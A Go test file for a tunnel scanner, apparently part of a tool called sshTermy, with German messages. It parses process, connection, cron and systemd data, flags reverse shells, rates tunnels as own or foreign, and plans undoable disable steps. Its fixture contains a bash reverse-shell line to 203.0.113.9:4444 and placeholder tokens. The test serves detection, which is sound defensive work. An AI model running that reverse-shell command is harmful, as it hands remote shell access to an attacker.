package tunnels

import (
	"os/exec"
	"strings"
	"testing"
	"time"
)

var now = time.Date(2026, 12, 21, 12, 0, 0, 0, time.UTC)

const linuxOut = `root=1
self=900 899
p=900|899|root|1|sh -c # SSHTERMY_TUNNELSCAN …
p=101|1|root|86400|/usr/bin/cloudflared tunnel --no-autoupdate run --token eyJhIjoiMTIzNDU2Nzg5MDEyMzQ1Njc4OTAxMjM0NTY3ODkwMTIifQ== web
p=102|1|deploy|3600|/usr/bin/autossh -M 0 -N -o ServerAliveInterval=30 -R 2222:localhost:22 tunnel@jump.example.org
p=103|1|alice|120|ssh -L 5432:db:5432 alice@bastion
p=104|1|alice|50|ssh admin@switch1
p=105|1|root|7200|/usr/sbin/tailscaled --state=/var/lib/tailscale/tailscaled.state
p=106|1|root|600|/usr/local/bin/sshtermy anker start --datei /etc/sshtermy-anker/anker.json
p=107|1|www-data|30|bash -c bash -i >& /dev/tcp/203.0.113.9/4444 0>&1
p=108|1|root|900|/usr/bin/frpc -c /etc/frp/frpc.toml
p=200|1|root|99999|sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups
p=201|200|bob|300|sshd: bob@notty
p=202|200|deploy|300|sshd: deploy@notty
rs=300|1|nobody|-1|python3 -c import socket
est=101|10.0.0.5:51000|198.41.192.7:7844
est=102|10.0.0.5:51001|192.0.2.10:22
est=105|10.0.0.5:41641|3.33.130.1:443
est=106|10.0.0.5:52000|198.51.100.20:443
est=300|10.0.0.5:53000|203.0.113.9:4444
est=108|10.0.0.5:54000|192.0.2.99:7000
lis=200|0.0.0.0:22|
lis=200|[::]:22|
lis=201|127.0.0.1:9000|
lis=202|127.0.0.1:8022|
cg=101|0::/system.slice/cloudflared.service
cg=102|0::/system.slice/cron.service
cg=103|0::/user.slice/user-1000.slice/session-4.scope
cg=105|0::/system.slice/tailscaled.service
cg=106|0::/system.slice/sshtermy-anker.service
cg=108|0::/system.slice/docker-abcdef0123456789abcdef.scope
unit=cloudflared.service|enabled|/etc/systemd/system/cloudflared.service|on-failure
unit=tailscaled.service|enabled|/lib/systemd/system/tailscaled.service|on-failure
unit=sshtermy-anker.service|enabled|/etc/systemd/system/sshtermy-anker.service|always
unit=wg-quick@wg0.service|enabled|/lib/systemd/system/wg-quick@.service|no
cron=/var/spool/cron/crontabs/deploy|@reboot /usr/bin/autossh -M 0 -N -R 2222:localhost:22 tunnel@jump.example.org
ct=abcdef0123456789abcdef|frp|snowdreamtech/frpc:latest|unless-stopped
ifa=tailscale0|100.101.102.103/32
ifa=wg0|10.8.0.2/24
wgep=wg0|203.0.113.50:51820
anchor=/etc/sshtermy-anker/anker.json|https://relay.example.de|AA11
sshd=port 22
sshd=allowtcpforwarding yes
sshd=gatewayports no
`

func find(h Host, tool string) *Tunnel {
	for i := range h.Tunnels {
		if h.Tunnels[i].Tool == tool {
			return &h.Tunnels[i]
		}
	}
	return nil
}

func TestParseLinux(t *testing.T) {
	h := Parse(linuxOut, now)
	if !h.Root {
		t.Error("root")
	}
	byTool := map[string]Tunnel{}
	for _, x := range h.Tunnels {
		byTool[x.Tool] = x
		if strings.Contains(x.Cmd, "SSHTERMY_TUNNELSCAN") {
			t.Errorf("Skript selbst gefunden: %+v", x)
		}
	}
	cf := byTool["cloudflared"]
	if cf.Start.How != "systemd" || !cf.Start.Persistent() || cf.Target == "" || strings.Contains(cf.Cmd, "eyJ") {
		t.Errorf("cloudflared: %+v", cf)
	}
	as := byTool["autossh"]
	if as.Target != "jump.example.org" || len(as.Forwards) != 1 || as.Forwards[0] != "-R 2222:localhost:22" {
		t.Errorf("autossh Ziel/Weiterleitung: %+v", as)
	}
	if as.Start.How != "cron" || as.Start.File != "/var/spool/cron/crontabs/deploy" || !as.Start.Persistent() {
		t.Errorf("autossh Start: %+v", as.Start)
	}
	ssh := byTool["ssh"]
	if ssh.Target != "bastion" || ssh.PID != 103 || ssh.Start.How != "hand" {
		t.Errorf("ssh -L: %+v", ssh)
	}
	for _, x := range h.Tunnels {
		if x.PID == 104 {
			t.Error("gewöhnliche ssh-Sitzung als Tunnel gezählt")
		}
	}
	if a := byTool["sshTermy-Anker"]; a.Relay != "https://relay.example.de" || a.RelayFP != "AA11" {
		t.Errorf("Anker: %+v", a)
	}
	if ts := byTool["Tailscale"]; len(ts.Ifaces) != 1 {
		t.Errorf("Tailscale Schnittstellen: %+v", ts)
	}
	if wg := byTool["WireGuard"]; wg.Target != "wg0" || wg.Start.Unit != "wg-quick@wg0.service" || len(wg.Remotes) != 1 {
		t.Errorf("WireGuard: %+v", wg)
	}
	frp := byTool["frp"]
	if frp.Start.How != "docker" || frp.Start.Container != "frp" || frp.Start.Restart != "unless-stopped" || frp.Config != "/etc/frp/frpc.toml" {
		t.Errorf("frp: %+v", frp)
	}
	shells, inbound := 0, 0
	for _, x := range h.Tunnels {
		switch x.Kind {
		case KindShell:
			shells++
			if len(x.Signs) == 0 {
				t.Errorf("Shell ohne Hinweis: %+v", x)
			}
		case KindInbound:
			inbound++
		}
	}
	if shells != 2 {
		t.Errorf("Reverse-Shells: %d, erwartet 2", shells)
	}
	if inbound != 2 {
		t.Errorf("ssh -R von außen: %d, erwartet 2", inbound)
	}
}

func TestClassify(t *testing.T) {
	h := Parse(linuxOut, now)
	c := Context{
		Relays:    []RelayRef{{Name: "Büro", Base: "https://relay.example.de:443", FP: "aa11"}},
		AutoRelay: true, ConnUser: "deploy", OwnRemote: []int{8022},
		Confirmed: map[string]string{},
		ConnHost:  "100.101.102.103",
	}
	for _, x := range h.Tunnels {
		if x.Tool == "cloudflared" {
			c.Confirmed[x.ID] = "Webseite"
		}
	}
	rs := Classify(h, c)
	lv := map[string]Rated{}
	for _, r := range rs {
		lv[r.Tool+"/"+r.User] = r
	}
	if r := lv["sshTermy-Anker/root"]; r.Level != Own || r.Toward != "Büro" {
		t.Errorf("Anker: %+v", r)
	}
	if r := lv["cloudflared/root"]; r.Level != Confirmed || r.Note != "Webseite" {
		t.Errorf("cloudflared bestätigt: %+v", r)
	}
	if r := lv["sshd/deploy"]; r.Level != Own {
		t.Errorf("eigener -R: %+v", r)
	}
	if r := lv["sshd/bob"]; r.Level != Unknown {
		t.Errorf("fremder -R: %+v", r)
	}
	if r := lv["Tailscale/root"]; !r.Lifeline {
		t.Errorf("Tailscale trägt die Verbindung: %+v", r)
	}
	if _, err := Plan(lv["Tailscale/root"], Disable, "x", false); err != ErrLifeline {
		t.Errorf("Abschalten der eigenen Leitung nicht gesperrt: %v", err)
	}
	_, _, bad, sus := Counts(rs)
	if sus != 2 || bad < 4 {
		t.Errorf("Zählung: rot %d, verdächtig %d", bad, sus)
	}
	// Fremdes Zertifikat: nicht der eigene Vermittler
	c.Relays[0].FP = "bb22"
	for _, r := range Classify(h, c) {
		if r.Tool == "sshTermy-Anker" && r.Level == Own {
			t.Error("Anker mit fremdem Fingerabdruck als eigener gezählt")
		}
	}
	// Über den Vermittler verbunden: Anker ist die Leitung
	c.Relays[0].FP, c.ViaRelay = "", true
	for _, r := range Classify(h, c) {
		if r.Tool == "sshTermy-Anker" && !r.Lifeline {
			t.Error("Anker trägt die Verbindung, nicht gesperrt")
		}
	}
}

func TestPlan(t *testing.T) {
	h := Parse(linuxOut, now)
	rate := func(tool string) Rated { return Rate(*find(h, tool), h, Context{}) }
	a, err := Plan(rate("cloudflared"), Disable, "20261221", false)
	if err != nil || a.Steps[0] != "systemctl disable --now 'cloudflared.service'" || a.Undo[0] != "systemctl enable --now 'cloudflared.service'" {
		t.Errorf("systemd: %+v %v", a, err)
	}
	a, _ = Plan(rate("cloudflared"), Quarantine, "x", false)
	if len(a.Steps) != 2 || !strings.Contains(a.Steps[1], "mask") || !strings.Contains(a.Undo[0], "unmask") {
		t.Errorf("Quarantäne: %+v", a)
	}
	a, _ = Plan(rate("frp"), Quarantine, "x", false)
	if !strings.Contains(a.Script(), "docker update --restart=no") || !strings.Contains(a.UndoScript(), "--restart='unless-stopped'") || !strings.Contains(a.Script(), "frpc.toml.sshtermy-aus") {
		t.Errorf("Docker: %s / %s", a.Script(), a.UndoScript())
	}
	a, _ = Plan(rate("autossh"), Disable, "x", false)
	if !strings.Contains(a.Script(), "#sshtermy-aus#") || !strings.Contains(a.Script(), "kill 102") || len(a.Undo) != 1 {
		t.Errorf("Cron: %+v", a)
	}
	a, _ = Plan(rate("ssh"), Stop, "x", false)
	if a.Steps[0] != "kill 103" || len(a.Undo) != 0 {
		t.Errorf("von Hand: %+v", a)
	}
	a, _ = Plan(rate("WireGuard"), Disable, "x", false)
	if a.Steps[0] != "systemctl disable --now 'wg-quick@wg0.service'" {
		t.Errorf("WireGuard: %+v", a)
	}
	w, err := Plan(Rated{Tunnel: Tunnel{Tool: "cloudflared", PID: 7, Start: Start{How: "service", Unit: "Cloudflared", Enabled: "Auto"}}}, Disable, "x", true)
	if err != nil || !strings.Contains(w.Script(), "Set-Service -Name 'Cloudflared' -StartupType Disabled") || !strings.Contains(w.UndoScript(), "-StartupType Automatic") {
		t.Errorf("Windows-Dienst: %+v %v", w, err)
	}
}

// Die Cron-Zeile wird genau so aus- und wieder einkommentiert.
func TestCronRoundTrip(t *testing.T) {
	if _, err := exec.LookPath("sh"); err != nil {
		t.Skip("kein sh")
	}
	dir := t.TempDir()
	f := dir + "/crontab"
	line := `@reboot /usr/bin/autossh -M 0 -N -R 2222:localhost:22 'tun nel'@jump.example.org # "x" $HOME`
	orig := "MAILTO=\"\"\n" + line + "\n0 3 * * * /usr/local/bin/backup\n"
	if err := exec.Command("sh", "-c", "printf '%s' \"$1\" > \"$2\"", "sh", orig, f).Run(); err != nil {
		t.Fatal(err)
	}
	run := func(s string) string {
		out, err := exec.Command("sh", "-c", "set -e\n"+s+"\ncat "+sq(f)).CombinedOutput()
		if err != nil {
			t.Fatalf("%v: %s", err, out)
		}
		return string(out)
	}
	off := run(cronComment(f, line, "stamp"))
	if !strings.Contains(off, "#sshtermy-aus# "+line+"\n") || !strings.Contains(off, "0 3 * * *") {
		t.Fatalf("auskommentiert:\n%s", off)
	}
	back := run(cronUncomment(f, line))
	if back != orig {
		t.Fatalf("zurück:\n%q\nstatt\n%q", back, orig)
	}
}

func TestRedact(t *testing.T) {
	for _, s := range []string{
		"cloudflared tunnel run --token eyJhIjoiMTIzNDU2Nzg5MDEyMzQ1Njc4OTAxMjM0NTY3ODkwMTIifQ==",
		"ngrok http 80 --authtoken=2abcDEF_ghiJKL",
		"chisel client --auth user:geheim https://x",
		"frpc --token=abc123",
		"curl https://user:pass@example.org/x",
	} {
		r := Redact(s)
		for _, bad := range []string{"eyJ", "2abcDEF", "geheim", "abc123", "pass@"} {
			if strings.Contains(r, bad) {
				t.Errorf("%q → %q enthält %q", s, r, bad)
			}
		}
	}
	if r := Redact("ssh -R 8080:localhost:80 /usr/local/lib/very/long/path/to/some/config/file/that/is/long.conf"); !strings.Contains(r, "long.conf") {
		t.Errorf("Pfad geschwärzt: %q", r)
	}
}

func TestWindowsParse(t *testing.T) {
	out := "windows=1\r\nroot=1\r\nself=10\r\np=4100|600|SYSTEM|3600|\"C:\\Program Files\\cloudflared\\cloudflared.exe\" tunnel run\r\n" +
		"est=4100|10.0.0.9:50000|198.41.192.7:7844\r\nsvc=Cloudflared|Running|Auto|4100|C:\\Program Files\\cloudflared\\cloudflared.exe tunnel run\r\n" +
		"svc=ngrok|Stopped|Auto|0|C:\\ngrok\\ngrok.exe service run\r\n"
	h := Parse(out, now)
	if !h.Windows || len(h.Tunnels) != 2 {
		t.Fatalf("%+v", h)
	}
	cf := find(h, "cloudflared")
	if cf == nil || cf.Start.How != "service" || cf.Start.Unit != "Cloudflared" || !cf.Start.Persistent() {
		t.Errorf("Dienst: %+v", cf)
	}
	if ng := find(h, "ngrok"); ng == nil || ng.Start.Unit != "ngrok" {
		t.Errorf("gestoppter Dienst: %+v", ng)
	}
}

func TestEdgesMap(t *testing.T) {
	r := func(tool, tgt string, l Level) Rated {
		return Rated{Tunnel: Tunnel{Tool: tool, Target: tgt, Kind: KindExpose}, Level: l}
	}
	hosts := []HostRated{
		{Name: "web01", Rated: []Rated{r("ngrok", "ngrok", Unknown)}},
		{Name: "db02", Rated: []Rated{r("ngrok", "ngrok", Confirmed)}},
		{Name: "app03", Rated: []Rated{r("ngrok", "ngrok", Unknown), {Tunnel: Tunnel{Tool: "sshTermy-Anker", Kind: KindRelay}, Toward: "Büro", Level: Own}}},
	}
	es := Edges(hosts)
	if len(es) != 2 || es[0].Target != "ngrok" || len(es[0].Hosts) != 3 || es[0].Level != Unknown {
		t.Fatalf("%+v", es)
	}
	lines := MapLines(es, func(l Level) string { return [...]string{"✓", "○", "×", "!"}[l] })
	joined := strings.Join(lines, "\n")
	if !strings.Contains(joined, "db02  ─┼──▶ × ngrok") || !strings.Contains(joined, "app03 ─────▶ ✓ Büro") {
		t.Errorf("Karte:\n%s", joined)
	}
}

func TestScriptsHaveMarker(t *testing.T) {
	for _, s := range []string{LinuxScript(), WindowsScript()} {
		if !strings.Contains(s, Marker) || strings.Contains(s, "@RE@") || strings.Contains(s, "@M@") {
			t.Error("Platzhalter im Skript")
		}
	}
}
